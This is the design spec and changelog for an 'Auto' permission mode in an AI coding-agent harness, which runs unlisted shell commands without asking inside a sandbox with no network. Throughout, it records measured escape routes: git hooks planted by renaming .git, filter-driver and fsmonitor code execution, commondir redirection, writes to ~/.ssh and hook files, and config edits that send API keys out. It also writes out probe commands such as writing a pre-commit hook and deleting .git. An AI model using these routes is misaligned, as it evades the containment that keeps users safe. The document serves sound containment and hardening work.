# Auto mode — Design Spec

Status: **IMPLEMENTED 2026-09-25; not closed.** The plan's Task 12 hand-check ran 2026-09-25
(H1–H7, recorded in §0.1); H8 and the non-hand-driven items (TUI, CLI startup flag, Linux in the
real UI) are still owed. Every task but 11 (this closure) and 12 has landed; implementation
review 1 found no blocker and its fixes land with the gate commit. §0.1 has the measured results
and §10 is updated to measured/residual. *(Previous status: "AGREED DIRECTION,
PRE-IMPLEMENTATION (2026-09-24, Revision 4)", kept below.)*

Previous status: **AGREED DIRECTION, PRE-IMPLEMENTATION (2026-09-24, Revision 4).** The direction
(sandbox-backed Auto, Codex-style) was agreed with the maintainer. **§12's questions are ratified
decisions (Q1–Q4 on 2026-09-23; Q5 — git history is destructible in Auto — and Q6 — `write`/`edit`
ask outside the project in every mode — on 2026-09-24), recorded inline and in §12.** Plan:
[auto-mode-plan.md](../plans/auto-mode-plan.md).

Tags used below: **[measured]** means someone ran it and the result is recorded here.
**[verified]** means read off the tree at `4a710d5` (Revision 4's reads: `4a50487`).
**[predicted]** means reasoned, not run.

---

## Revision 4 (2026-09-24) — changelog

One new maintainer ruling (§12 Q6), which turns §10.5's protected-path tripwire into file-tool
containment.

1. **Q6 ratified: `write` and `edit` Ask when the target is outside the project, in every mode.**
   They are unsandboxed and were `Allow` everywhere [verified: `AllowlistPolicy::decide`,
   `crates/core/src/policy.rs` ~:291, returns `Allow` for every tool but `bash` and the two MCP
   tools; `tools::path::resolve` is lexical and pinned as not-containment by
   `resolve_is_not_containment` and `resolve_dotdot_can_climb_above_cwd`]. So in Ask **and** Auto
   the model could write `~/.bashrc`, `~/.ssh/authorized_keys` or `$HEPH_STATE_DIR/hooks.json`
   without asking. Hooks run unconfined, so the last one is code execution. Precedent: codex
   auto-approves `apply_patch` only when every path is inside the sandbox's writable roots and asks
   otherwise (`codex-rs/core/src/safety.rs:60`, `:121`). claude-code confines `acceptEdits` to the
   working directory: it fixed a symlinked-parent escape from it (`CHANGELOG.md:4043`) and asks
   before writing config files that grant code execution even inside it (`:1920`).
2. **"The project" is the sandbox's writable roots: the session cwd and `std::env::temp_dir()`.**
   One function builds that list for both the bash sandbox and the file-tool check, so the two
   cannot disagree. Writes under the temp dir do **not** ask, following codex's
   `workspace_write`, which makes `$TMPDIR` and `/tmp` writable (`codex-rs/protocol/src/permissions.rs:766-778`).
   On macOS `/tmp` is not `temp_dir()`, so it asks there, as the sandbox denies it there. §10.5.
3. **Canonicalization reuses Revision 3's mechanism** (longest existing ancestor, then re-append
   the missing tail). It runs through `SandboxPolicy::new`, the sandbox crate's own
   `canonicalize`, so `core`'s production code still names no `std::fs` [verified: zero non-test
   hits today]. The containment compare is **case-sensitive**. The protected-list compare stays
   case-insensitive. Each choice can only add an Ask, never remove one (§10.5).
4. **The decision lives inside `AllowlistPolicy::decide`.** The ruled stack order stays as it is.
   `ModePolicy` stays pure. Plan still denies. A child's `Ask` still becomes `Deny`. §10.5.
5. **§10 changes.** Item 2 is rewritten. `hooks.json`, the MCP pin store and the daemon registry
   now ask, because they are outside the project; that item closes. Three new residuals are named
   there: check-then-use (claude-code fixed the same race, `CHANGELOG.md:10`); a project that
   *contains* the user's dotfiles (started in `$HOME`); and `memory`'s fixed target above a nested
   cwd. The Linux absent-`hephaestus.toml` gap (item 11) stays: *bash* can still create it.

---

## Revision 3 (2026-09-24) — changelog

Round-2 reviewer findings fixed, one new maintainer ruling. Every item below was measured by the
reviewer, and the ones tagged *(re-measured)* were run again for this revision [macOS 26.6.2, git
2.50.1, APFS; Linux `rust:1-bookworm`, bubblewrap 0.8.0, git 2.39.5].

1. **Q5 ratified — git history is destructible in Auto, and that is accepted** (claude-code's
   precedent: `.git` writable except hooks/config). Revision 2 said "committed work survives"
   (§7(b), §10.4). **That was false.** *(re-measured)* Under the exact macOS profile, `rm -rf .git`
   exits 1 but leaves only `config hooks` behind, and host-side `git log` then says *not a git
   repository*. Linux does the same. Hephaestus's own `refs/hephaestus/turns/*` baselines go
   with it. The `.git` literal carve-out stops a *rename*, not deletion of what is inside. §7,
   §10.4, the prelude (§8.4) and the tooltip (§8.6) now say so plainly: **"pushed work is safe;
   local history is not protected."**
2. **Linux `.git` carve-out corrected.** Revision 2 said ro-binding `hooks` + `config` also stops
   a rename of `.git` on Linux. **False**: `mv .git .g && mkdir -p .git/hooks` succeeded and
   persisted, so a hook planted there runs on the user's next host-side git. Plan Task 2's literal
   `--ro-bind .git .git` breaks every commit (*index.lock: Read-only file system*). **Fix**
   *(re-measured)*: on bwrap, a *directory* `Literal` becomes a writable self-bind,
   `--bind <cwd>/.git <cwd>/.git`, placed **before** the two `--ro-bind`s. `mv .git .g` then fails
   with *Device or resource busy*. `git commit`, `branch`, `checkout` and `gc` still work, and hook
   or config writes fail. **Order is load-bearing** *(re-measured)*: with the self-bind *after* the
   ro-binds, it masks them and hook and config writes succeed. See §7.
3. **Harness git hardening (§10.1) matches the Task 0 rework.**
   - All overrides now go through `GIT_CONFIG_COUNT`/`GIT_CONFIG_KEY_n`/`GIT_CONFIG_VALUE_n`. A
     driver name containing `=` got past `GIT_CONFIG_PARAMETERS`'s single-quote scheme.
   - Driver names are enumerated with `--name-only -z`.
   - `GIT_DIR`/`GIT_COMMON_DIR`/`GIT_WORK_TREE` are set explicitly when `.git` is a directory. A
     planted `commondir` won the race in 16 of 60 runs before this change and 0 of 60 after.
   - `filter.<n>.required=false` is set for each driver. Without it, git-lfs makes `git add` exit
     128. The cost: LFS files are snapshotted as full blobs.
   - `core.hooksPath=/dev/null` is **load-bearing**, because `update-ref` runs the
     `reference-transaction` hook. Revision 2's "`commit-tree` runs no hooks, so snapshots are
     safe" was the wrong argument and is struck in §7 and §10.4.
   - Three residual race sources are named: include targets, `config.worktree` under
     `extensions.worktreeConfig`, and `.git` being a file.
4. **Nested-repo fsmonitor plant** (new §10.4 item). A sandboxed command made a nested
   `sub/.git` with `core.fsmonitor=<cmd>` and added a gitlink to the outer `.git/index`. The
   user's next host-side `git status` **ran** `<cmd>`, unconfined. No cheap fix exists that keeps
   Q1's "commit works", so this is recorded as a measured caveat, next to `commondir` and
   `config.worktree`. §7(a)'s claims are toned down to match: the carve-out closes the two
   *direct* routes, not config-driven execution in general.
5. **`hephaestus.toml` is carved out, and both config files are covered even when they do not
   exist yet.** Sandboxed bash could write `./hephaestus.toml`. A changed `base_url` makes the next
   daemon send conversations, and `HEPH_OPENAI_API_KEY`, to that host. That escapes "no network".
   Revision 2's carve-outs only covered files that already existed, so an absent `.mcp.json` could
   also be created.
   - **macOS** *(measured here)*: a `literal` deny on a path that does not exist blocks every way
     of creating it: redirect, `touch`, `mv` over it, symlink, hard link and `mkdir`. It also blocks
     the upper-case spellings on case-insensitive APFS (`HEPHAESTUS.TOML`, `.MCP.JSON`,
     `.GIT/CONFIG`), and `git commit` still works.
   - **Linux** *(measured here)*: every bwrap way of protecting an absent path leaves a file or
     directory behind on the host. `--ro-bind /dev/null P` and `--ro-bind-try` leave an empty
     `0444` file. An empty directory bound there leaves an empty directory. `--symlink` protects
     nothing. So on bwrap an absent literal is **skipped** and the gap is stated (§7.1, §10).
6. **The `write`/`edit`→Ask rule (§10.5) no longer trusts a lexical path.**
   `tools::path::resolve` is lexical. `.GIT/CONFIG` (case-insensitive APFS) and a symlink to
   `.git/config` both got past a text compare. The check now compares case-insensitively and
   canonicalizes the longest existing ancestor. The list grows to include `.git/commondir`,
   `.git/config.worktree`, a `.git` *file* at the root, `hephaestus.toml` and `.mcp.json`.
7. **The CLI default (§8.5) now names where it lives.** It is a `Server` setting, like
   `max_turns`, not only an `AgentConfig` field, because `AgentConfig` is `None` on a daemon that
   runs on discovered providers only. The spawned daemon's argv carries the flag. Seeding applies
   to a **client** `session/create` only, never to a child session.

---

## Revision 2 (2026-09-23) — changelog

Reviewer findings fixed and the four open questions ratified. What changed and why:

1. **Q1 `.git` ratified — protect only `.git/hooks` + `.git/config`, keep the rest writable so
   `git commit` works in Auto.** Precedent: claude-code keeps `.git` writable with `hooks/`+`config`
   denied; codex protects all of `.git`. **Measured on both backends** [macOS 26.6.2, Linux bwrap
   0.8.0]: with `.git/hooks` (subpath) + `.git/config` (literal) read-only and the rest of `.git`
   writable, `git add`/`commit`/`branch`/`checkout`/`gc` all succeed, and a write to `.git/hooks` or
   `.git/config` fails. **But** with *only* those two denied, `mv .git .g` succeeded on macOS — a
   sandboxed command renames the whole `.git`, plants a hook, renames it back, and the planted hook
   then runs on the user's next host-side `git`. The fix, also measured: deny the `.git` **path
   literal** too, so `.git` cannot be renamed or replaced (and a worktree/submodule `.git` *file*
   pointer cannot be planted). Residual, honestly recorded in §10: because Q1 keeps the rest of
   `.git` writable, a sandboxed command can still write `.git/commondir` (measured: a planted
   `commondir` redirected git to an attacker-controlled common dir whose hooks ran host-side). See §7.
2. **[blocker] Harness-side git config code-execution (new Task 0, ships even if Auto slips).**
   `crates/vcs` runs `git add -A` host-side, unconfined, twice per turn (dispatch.rs ~:4446/~:4862)
   with only `GIT_CONFIG_PARAMETERS='core.quotepath=false' 'diff.external=' 'core.pager=cat'`.
   **Measured** (git 2.50.1): a planted `.git/config` `[filter "x"] clean=<cmd>` + in-tree
   `.gitattributes` `* filter=x`, and `core.fsmonitor=<cmd>`, both **execute host-side** on the next
   `git add -A`. `write`/`edit` are Allow and unsandboxed in every mode, so the model can plant this
   unasked in Ask *and* Auto — a pre-existing hole in Ask. Neutralization **measured to work**: blank
   `core.fsmonitor=` unconditionally *and* enumerate filter driver names from config and blank each
   `.clean/.smudge/.process`. `-c core.attributesFile=/dev/null` + `GIT_ATTR_NOSYSTEM=1` do **not**
   cover in-tree `.gitattributes` (measured: filter still ran). See §10.1 and Task 0.
3. **`.mcp.json` made read-only in the Auto sandbox** (same carve-out mechanism), and §10 states what
   actually protects the user (MCP fingerprint pinning, not the read-only bit). See §7.1, §10.
4. **macOS Seatbelt hardened**: `(deny user-preference-write)` — **measured**: `defaults write` fails,
   `defaults read`/xcrun/git unaffected. TIOCSTI `/dev/tty` injection: `(deny file-ioctl (literal
   "/dev/tty"))` profile parses and loads; the injection itself could **not** be reproduced here (no
   controlling tty in the probe session), so it is tagged [reviewer-measured / predicted]. See §5.4.
5. **Q3 ratified — Linux hides `/run` with `--tmpfs /run` in Auto.** **Measured**: it hides
   `/run/user/*` bus/daemon sockets while `/var/run → /run` still resolves; and abstract-namespace
   sockets are already unreachable under `--unshare-net` (measured: refused). So
   `Caveat::UnixSocketsReachable` is **narrowed, not deleted**: what remains is path-bound sockets
   **outside** `/run` (e.g. a socket under `/tmp`, a shared writable root — measured: still reachable).
   docker.sock and the systemd user bus (under `/run`) are now closed. See §5.3.
6. **Q2 ratified — YES to a CLI flag + config default** (`--permission-mode auto`, a `[permission]`
   key). Still refused on a non-enforcing host. New task. **Q4 ratified — accept losing localhost on
   macOS in Auto.** See §12, §8.5.
7. **Task 4 version pins**: a `SCHEMA_VERSION`/`PROTOCOL_VERSION` bump also breaks the historical
   delta pins in `crates/events/src/surface.rs` (~:1058, `before+1+1+1`),
   `crates/events/src/hooks.rs` (~:411, `before+1+1+1`) and `crates/protocol/src/lib.rs` (~:547,
   `before+1`) — each extends by one more `+1`. Added to the plan's Task 4 file list.

Parent specs, all shipped and binding: [permission-modes.md](permission-modes.md) (the mode enum,
`ModePolicy`, the wire, the prelude seam, and the two refusals this spec must answer),
[sandbox-crate.md](sandbox-crate.md) and [sandbox-linux.md](sandbox-linux.md) (the vocabulary
this spec widens), [subagents.md](subagents.md) §5.3 (`NoAsk`),
[concurrent-turns.md](concurrent-turns.md) (detached children), [mcp.md](mcp.md) §6 (pins).

---

## 0. The decision on one screen

**Auto is a third `PermissionMode` arm.** In Auto, a `bash` call that the allowlist would have
asked about runs **without asking**. It is safe to skip the question because, in Auto, every
`bash` call runs in a **tighter sandbox** than Ask uses:

- file writes only under the session's project directory and the temp directory (as today);
- the project's `.git/hooks`, `.git/config`, the `.git` path itself, `.mcp.json` and
  `hephaestus.toml` are **read-only** (the rest of `.git` stays writable so `git add`/`commit`
  work — §7). **Local git history is therefore destructible**: `rm -rf .git` empties everything
  except hooks/config (ratified 2026-09-24, §12 Q5). Pushed work is safe; local history is not
  protected;
- **no network**: no internet, no DNS, no connections to services already running on this
  machine (and on macOS, no Unix-domain sockets either; on Linux, `/run` is hidden — §5.3).

Everything else behaves exactly as in Ask. MCP calls still ask. A hook that asks still asks.
The file tools (`write`, `edit`) ask for any target outside the project, and for the protected
list inside it, **in every mode** (ratified 2026-09-24, §12 Q6, §10.5).

| # | Question | Ruling | § |
|---|---|---|---|
| 1 | What does Auto change? | One decision: `bash` + inner `Ask` + enforcing sandbox → `Allow`. Nothing else moves. | §4 |
| 2 | Network? | **Denied in Auto**, on both backends, loopback included on macOS. The way out is switching back to Ask. | §5 |
| 3 | Escape hatch (run unsandboxed / with network after approval)? | **Out of the MVP.** The model sees the raw failure plus a standing prelude line; the human switches mode. | §6 |
| 4 | `.git`? | **`.git/hooks` + `.git/config` + the `.git` literal read-only; the rest writable so `git commit` works** (ratified 2026-09-23 — §12 Q1). History is **destructible** and that is accepted (ratified 2026-09-24 — §12 Q5). `.mcp.json` + `hephaestus.toml` also read-only, even when absent (macOS; Linux gap — §7.1). | §7 |
| 5 | Plumbing | `PermissionMode::Auto`, wire `"auto"`, `SCHEMA_VERSION` +1, `PROTOCOL_VERSION` +1, no new method, event, or column. | §8, §9 |
| 6 | Honesty | Chip + tooltip, transcript mode row, a per-card tag on commands that ran unasked, TUI status segment. | §8.6 |
| 7 | Harness git hardening | Every `crates/vcs` git invocation neutralizes config-driven code execution (`core.fsmonitor`, filter drivers) — ships even if Auto slips (§10.1). | §10.1 |
| 8 | CLI / config default | `--permission-mode auto` + a `[permission]` config key (ratified 2026-09-23 — §12 Q2). Refused on a non-enforcing host. | §8.5 |
| 9 | Refused / deferred | Classifier reviewer, escape hatch, per-host network allowlist, denial footer — each with a trigger. | §11 |
| 10 | File tools outside the project | **`write`/`edit` Ask outside the project (the sandbox's writable roots: cwd + temp dir) and on the protected list, in every mode** (ratified 2026-09-24 — §12 Q6). Plan still denies them. | §10.5 |

**One sentence for the user:** *"Auto runs shell commands without asking, but only inside a
sandbox that can write this project (not its `.git` hooks/config, `.mcp.json` or
`hephaestus.toml`) and the temp dir, and cannot reach the network. Pushed work is safe; local
history is not protected."*

### 0.1 Measured at closure (plan Task 11, 2026-09-25)

**GATE RESULTS (2026-09-25, review fixes commit `fb4d94d`):** macOS — `cargo nextest run
--workspace` 3124/3124 passed (4 skipped); `cargo clippy --workspace --all-targets -D warnings`
clean; tokio in core/server 0; `scripts/check_boundaries.py` OK; `npm --prefix web run check` 1171
passed. Linux container (Docker `rust:1-bookworm`, bubblewrap 0.8.0, git 2.39.5, unprivileged
user): core 465, sandbox 77 unit + 25 enforcement, vcs 73, `auto_mode_e2e` 12,
`permission_modes_e2e` 9 — all passed. The earlier two-test eviction flake did not recur. *(Same
numbers as the plan's result block.)*

**Version census against §9.** Every predicted delta held: `SCHEMA_VERSION` 9 → 10,
`PROTOCOL_VERSION` 21 → 22, `PermissionMode` 3 arms, `Network`/`Caveat`/`PolicyError` 2/2/3,
`ReadOnlyKind` new, `JournalEvent` 38 and `SurfaceEvent` 5 unchanged, 13 crates, `Cargo.lock`
166, two generated web files modified and none added. **One miss:** the public sandbox API also
gained `probe_backend`, `is_directory`, `ensure_dir`, `Enforcement::network` and
`Backend::caveats_for` (none on the wire). Full table: the plan's "Result — closure".

**What implementation review 1 changed in this design** (no blockers; fixes land with the gate
commit):
- The Auto carve-out also covers **`.git/commondir` and `.git/config.worktree`**. macOS protects
  them even when absent. Linux protects them only when present.
- `.git/config` and `.git/hooks` are carved out only when `.git` is a **directory**, so linked
  worktrees and submodules (where `.git` is a file) work in Auto. The `.git` literal still covers
  the file case.
- An absent `.git/hooks` is **created empty** at Auto policy-build time, then protected.
- **Symlinked protected paths.** macOS protects the name. Linux protects only the resolved target,
  and only when it is inside the roots; the link name itself can be replaced on Linux.
- **bwrap is probed at runtime** (`sandbox::probe_backend`, cached), only when Auto is requested.
  §4.2's "the startup probe is not this item" is superseded.
- **Harness git capture** resolves the repo once (a clean `rev-parse`, inherited `GIT_*`
  removed, toplevel must be the root or an ancestor) and pins `GIT_DIR`/`GIT_COMMON_DIR`/
  `GIT_WORK_TREE` from it. It refuses a repo whose local config has `[include]`/`[includeIf]`
  (this narrows §10.1's first residual race; the cost is no per-turn diff view for such repos).
  Linked worktrees work; `GIT_COMMON_DIR` is taken from `rev-parse`, not forced to `.git`.
  The Head capture is skipped when the Baseline was `NoRepository`, so a repo the model creates
  mid-turn is never captured.
- CLI: `--permission-mode=VALUE` works; a missing value is an error; a notice names the config
  file when Auto came from `[permission] default_mode`. A failed seed append leaves the session
  in Ask with a notice.

**Plan Task 3 (Linux container).** Run during review. Two eviction tests
(`step::…oversized_child_message…`, `turn::tests::worked_example_matches_the_spec`) failed in 2
cold, fresh-container, non-root runs and passed in 9+ warm runs. **Unexplained**; tracked. Final
counts go under GATE RESULTS.

**Plan Task 12 (hand-check in the real product, 2026-09-25).** Installed binary + web UI, Ollama
`qwen3.8:27b-mlx`, fresh git repo. H1–H7 ran; H8 and the non-hand-driven items below are still
owed, so this item is not closed.

| # | Result |
|---|---|
| H1 | Ask — `python3 -c "print(6*7)"` stopped at an approval card ("python3: not on the v1 allowlist"); denied, model reported it. Switched to Auto via the chip: transcript row "permission mode · ask → auto"; chip tooltip shows the full Auto text incl. "Pushed work is safe; local history is not protected"; the Auto prelude was injected as a synthetic message. |
| H2–H5 | In Auto, one bash call, no approval, card tagged "AUTO · SANDBOXED · OFFLINE": `python3` printed 42; `curl https://example.com` exit 7 (even the local proxy at 127.0.0.1:9090 refused); `echo evil > .git/hooks/pre-commit` → "Operation not permitted", exit 1, host `.git/hooks` has only samples; `echo more >> README.md && git commit -qam auto-commit` → commit_ok, commit visible in host `git log`. |
| H6 | Auto — write tool to `/Users/<user>/heph-hc-probe.txt` stopped at an approval card ("…is outside the project: file tools write without asking only inside <project> and the temp directory"); denied; no file on disk. |
| H7 | Chip cycle auto → plan → ask (transcript rows for each); Ask prelude injected; the same `python3` command asks again. |
| H8 | *Unmeasured* — osascript/`open` needs the maintainer present. |
| TUI (Shift+Tab cycle, `auto · sandboxed` segment) | Not hand-driven — covered by unit tests only. |
| CLI `--permission-mode auto` at startup | Not hand-driven. |
| Linux in the real UI | Not hand-driven — container tests only. |

---

## 1. What is true today

Everything in this section was checked against the tree or run on this machine. Two of the facts
contradict what the brief for this spec assumed; they are marked **(correction)**.

**Modes and policy** — [verified]

- `PermissionMode::{Ask, Plan}` (`crates/events/src/mode.rs`), wire spelling `"ask"`/`"plan"`.
  The mode is a fold over `JournalEvent::PermissionModeChanged`, captured once at turn start
  (permission-modes.md Ruling P10).
- Stack, outside → inside: `NoAsk` (children only) → `ModePolicy` → `PinningPolicy` →
  `AllowlistPolicy` (`crates/server/src/dispatch.rs` `wrap_session_policy`,
  `crates/server/src/delegate.rs` `wrap_child_mode_policy`).
- `AllowlistPolicy::decide` (`crates/core/src/policy.rs` ~:291) answers `Allow` for every tool
  except `bash`, `mcp_search`, `mcp_call`. For `bash` it answers `Allow` if every command in the
  parse tree is allowlisted, otherwise **`Ask`**. It never answers `Deny` for `bash`.
- `ModePolicy` is **narrow-only**: no path turns a non-`Allow` into `Allow`
  (`policy.rs` ~:504, pinned by `lattice_ask_is_identity_and_plan_never_asks_and_never_manufactures_allow`).

**`write` and `edit` are not sandboxed and not confined to the project** — [verified]. They run
in-process (`LocalFsOperations`), and `crates/tools/src/path.rs` has tests named
`resolve_is_not_containment` and `resolve_dotdot_can_climb_above_cwd`. They are already `Allow` in
Ask, for any path the user can write. This matters in §4. **Revision 4 changes it (§12 Q6,
plan Task 0b):** they will Ask outside the project in every mode. They stay unsandboxed; the
containment is a policy check, not an OS one (§10.5).

**The sandbox** — [verified] unless tagged

- Every `bash` call goes through `SandboxedExec` (`crates/core/src/sandboxed.rs`), built once per
  turn in `Agent::new` (`crates/core/src/turn.rs:290`).
- Writable roots: the session cwd and `std::env::temp_dir()` (`sandboxed.rs` `SandboxedExec::new`).
- Reads: unrestricted (`Reads::Unrestricted`). Network: **uncontrolled** (`Network::Uncontrolled`,
  `crates/sandbox/src/policy.rs`) on **both** backends. sandbox-crate.md §3.4 ruled network out of
  the vocabulary on purpose, and sandbox-linux.md §3.5 rejected `--unshare-net` for the same reason.
- macOS profile: `(allow default)` then `(deny file-write*)` plus per-root allows. Linux argv:
  `bwrap --unshare-user --ro-bind / / --dev /dev [--bind R R]… -- cmd`.
- `confine` returns `Partial` on macOS and Linux, `Unenforced::UnsupportedPlatform` elsewhere. It
  **never** returns `Unenforced::BackendUnavailable`: no startup probe exists. On a Linux host
  without bwrap, every `bash` call fails closed with exit 127 (`sandboxed.rs`
  `is_runner_failure` doc).
- **(correction) The enforcement label is not in the transcript.** `ToolCallDispatched` has no
  label field. `SandboxedExec::last_enforcement()` has no production caller. Nothing in production
  produces `ErrorClass::SandboxDenied`, and `is_runner_failure` has no production caller either. So
  there is no "denial classifier" wired today — only a helper.

**Children** — [verified]. A blocking child inherits the parent turn's captured mode and runs
under `NoAsk(ModePolicy(mode, …))`. A **detached** child folds its *own* session's mode, which is
`Ask` (`dispatch.rs` `wrap_session_policy` doc; concurrent-turns.md §6).

**No CLI flag, no config key** sets the mode today [verified].

**New measurements for this spec** — [measured], macOS 26.6.2 with `/usr/bin/sandbox-exec`, and
Linux in `rust:1-bookworm` (bubblewrap 0.8.0, kernel 6.12.76-linuxkit, run as root,
`--security-opt seccomp=unconfined`, the sandbox-linux recipe):

| Probe (inside the sandbox) | macOS today | macOS + `(deny network-outbound)` | Linux today | Linux + `--unshare-net` |
|---|---|---|---|---|
| `curl https://example.com` | 200 | exit 6, *Could not resolve host* | 200 | exit 6 |
| `getaddrinfo("example.com")` | resolves | fails | resolves | *Temporary failure in name resolution* |
| Connect to a listener on host `127.0.0.1` | ok | *Operation not permitted* | ok | *Connection refused* (separate namespace) |
| Listen + connect on loopback inside the sandbox | ok | *Operation not permitted* | ok | **ok** (private loopback) |
| Connect to a Unix socket on the host (`ssh-add -l`, a test socket) | ok | *Operation not permitted* | ok | **ok** — not blocked |
| `curl` through `HTTPS_PROXY=127.0.0.1:9090` (a proxy on this machine) | 200 | exit 7 | — | — |
| UDP to `8.8.8.8:53`, IPv6 connect, `dig @8.8.8.8` | ok | all refused | — | — |
| `git status`, `git log`, `cargo metadata --offline`, `node -v`, `npm --version`, `xcrun --show-sdk-path`, `logger` | ok | ok | — | — |
| `launchctl submit … touch <outside>` | — | exit 1, nothing written (launchd refuses a sandboxed client) | — | — |

Two more measured facts: a **read-only `.git` carve-out** inside a writable root works on both
backends (§7), and on macOS **the order of two nested `subpath` rules matters** — the later rule
wins. `(deny … (subpath R/.git))` placed *before* `(allow … (subpath R))` protects nothing; placed
after, it holds. (This narrows a parenthetical in `seatbelt.rs`'s `PROFILE_PREAMBLE` doc that says
rule order does not matter; §13 lists the amendment.)

---

## 2. What the other harnesses do

| Harness | Their "auto" | Network in that mode | Escape hatch |
|---|---|---|---|
| **codex** | Preset `id: "auto"` = `AskForApproval::OnRequest` + workspace-write (`codex-rs/utils/approval-presets/src/lib.rs:40-49`, description: *"Approval is required to access the internet or edit other files"*). Denials go back to the model (`reports/codex.md:42`). | **Restricted by default**: `PermissionProfile::workspace_write()` passes `NetworkSandboxPolicy::Restricted` (`codex-rs/protocol/src/models.rs:517`). Linux uses `--unshare-net` (`codex-rs/sandboxing/src/bwrap.rs:78`). | Model sets `sandbox_permissions: "require_escalated"` + a `justification` question (`codex-rs/core/src/tools/handlers/shell_spec.rs:248-258`); a newer form asks for `network.enabled` *inside* the sandbox (`prompts/templates/permissions/approval_policy/on_request_rule_request_permission.md`). Also a read-only `.git` carve-out (`codex-rs/protocol/src/permissions.rs:789`). |
| **claude-code** | Two things share the word. `autoAllowBashIfSandboxed` skips the Bash prompt when the sandbox is on (`reports/claude-code.md:48`, `examples/settings/settings-bash-sandbox.json:5`). Separately, its **`auto` mode is an LLM classifier** (`reports/claude-code.md:46`). | Sandbox network goes through a proxy with a domain allowlist; unknown hosts prompt live (`CHANGELOG.md:289`, `:822`). | `dangerouslyDisableSandbox`, with two shipped bugs where it ran **without** a prompt (`CHANGELOG.md:2956`, `:4424`). `sandbox.failIfUnavailable` refuses to run unsandboxed (`:3546`). |
| **openclaw** | `ExecMode "auto"`: allowlist hits run, misses go to a model reviewer (`reports/openclaw.md:43`). | Container sandbox defaults to `network: none` (`reports/openclaw.md:45`). | `/elevated`, "the audited escape hatch". |
| **deepagents** (`dcode`) | `ApprovalMode ∈ {MANUAL, AUTO, YOLO}`, cycled with Shift+Tab (`reports/deepagents.md:49`). | — | — |
| **pi** | None, on purpose: *"A partial in-process sandbox would be easy to misunderstand as a security boundary"* (`reports/pi.md:58`). | — | — |

**What this decides for us.** (a) The shape the maintainer asked for is codex's `auto` preset,
which is the same bet as claude-code's `autoAllowBashIfSandboxed`: *containment replaces the
question*. (b) Every harness that runs commands unasked **and** has an OS or container sandbox
turns the network off by default (codex, openclaw). (c) pi's objection is the one this spec must
answer, and it is answered by labels and by §10's list of what Auto does *not* contain — not by
claiming the sandbox is complete.

---

## 3. How this squares with the shipped refusals

permission-modes.md refused two arms and set one invariant. Auto is neither refused arm, and it
repeals the invariant for exactly one cell. Each point, plainly:

**`AutoEdit` (Refusal 1) is untouched.** It was refused because `write`/`edit` are already
`Allow`. Auto changes `bash`, not writes. The standing test `auto_edit_would_be_a_no_op` stays green
and keeps meaning what it meant. *(Revision 4: after Q6, "already `Allow`" holds inside the
project only. Outside it and on the protected list they `Ask`, and an `acceptEdits`-style arm
would ask there too, as claude-code's does. So `AutoEdit` would still change zero cells, and the
refusal stands. Task 0b amends the test's doc and adds in-project assertions. §13 has the
permission-modes.md note.)*

**Narrow-only is repealed for one cell, by name.** Today: *no path through `ModePolicy::decide`
produces `Allow` from a non-`Allow`* (permission-modes-plan.md Global Constraint 6). After:

> **Ruling A0.** `ModePolicy` produces `Allow` from a non-`Allow` in **exactly one cell**:
> mode `Auto`, tool `bash`, inner decision `Ask`, and the Auto sandbox reports enforcement
> (`is_enforced()`). Every other cell of every mode is unchanged. A lattice test enumerates all
> cells and asserts the count of widened cells is **one**.

What does **not** change: `GateOutcome::Proceed` is still the only thing that licenses a dispatch
(Global Constraint 18). `ModePolicy` stays pure. `Policy`, `Approver`, `PolicyDecision`, `gate`,
`speculation_safe`, `run_step` get zero new parameters or arms. `speculation_safe` stays
`read`/`grep`/`glob` only, so an Auto-allowed `bash` never starts speculatively.

**Auto is not `Bypass` (Refusal 2).** Bypass stays refused. The differences are the argument:

| | Bypass (refused) | Auto |
|---|---|---|
| What stops asking | Everything | `bash` only |
| MCP (servers run unconfined) | Allowed | **Still asks** |
| Needs an enforcing sandbox | No | **Yes** — refused otherwise (§4.2) |
| Network | Whatever the host has | **Off** |
| Hook `ask` | Overridden | **Still asks** (gate applies hooks after the policy) |
| Pins / `AllowAlways` | Moot | Kept; Ask still uses them |

Refusal 2's first ground was *"this harness cannot honestly pair it with an enforcement claim"*.
Auto pairs itself with a `Partial` label and names every caveat (§8.6, §10). Its trigger said
bypass could only land *"as a run posture with a sandbox precondition"*; Auto has the sandbox
precondition but widens one tool, not every tool, which is why it is a chip arm and bypass is not.

**The classifier is a different item.** permission-modes.md §0 said a reviewer-model mode *"is a
different experiment"*. It still is. claude-code's `auto`, openclaw's auto-reviewer and codex's
Guardian are a possible **later layer on top of Auto** (§11), not part of it.

**sandbox-crate.md §3.4 kept the network out of the vocabulary for three reasons.** Each is
answered, not waived: *unaudited* → the rule is now written and tested on both backends (§5);
*differs per backend* → it does (Linux leaves Unix sockets reachable), and the label says so
through a caveat; *silent failure* (`curl` returning `000` with exit 0) → measured non-zero exits
with a readable message on both backends (exit 6/7, *Operation not permitted*).

---

## 4. Decision 1 — exactly what Auto changes

### 4.1 Per tool

| Tool | Ask | **Auto** | Why |
|---|---|---|---|
| `read`, `grep`, `glob` | `Allow` | `Allow` | unchanged |
| `write`, `edit` | `Allow` inside the project; **`Ask`** outside it or on the protected list | same as Ask | unchanged by Auto; not sandboxed in any mode (§1); the Ask cells are Q6 (§10.5), in every mode |
| `memory` | `Allow` | `Allow` | unchanged |
| `bash`, allowlisted | `Allow` | `Allow` — **but in the Auto sandbox** | same decision, tighter box |
| `bash`, off the allowlist or unparseable | `Ask` | **`Allow`, in the Auto sandbox** | the one widened cell (Ruling A0) |
| `mcp_search`, `mcp_call` | pin, else `Ask` | pin, else **`Ask`** | MCP servers run outside the sandbox; the sandbox contains nothing about them |
| `task` | `Allow` | `Allow`; blocking child inherits Auto (§8.5) | unchanged |
| `todo` | `Allow` | `Allow` | writes only the log |
| Any tool, `PreToolUse` hook returns `ask` | asks | **asks** | hooks narrow after the policy (hooks.md §4.2); claude-code had to fix the opposite (`CHANGELOG.md:1060`) |

An unparseable `bash` line is widened too. The parse tree was how Ask decided *whether a human
must look*; in Auto the sandbox, not the parse, is the boundary. A line that confuses the parser
is not less contained.

### 4.2 The precondition: an enforcing sandbox

> **Ruling A1.** Auto widens only when the Auto sandbox reports `is_enforced()`. The check calls
> the same pure `confine` that `SandboxedExec` calls, on an empty command, with the Auto policy.
> No IO. It runs in two places: `session/setMode { mode: "auto" }` **refuses** on a host that is
> not enforced (the error names the label), and `ModePolicy` falls back to the identity function if
> it is ever built in Auto on such a host (defense in depth).

This is claude-code's `sandbox.failIfUnavailable` (`CHANGELOG.md:3546`) as a precondition rather
than a setting. On macOS and Linux the check always passes, because `confine` always reports
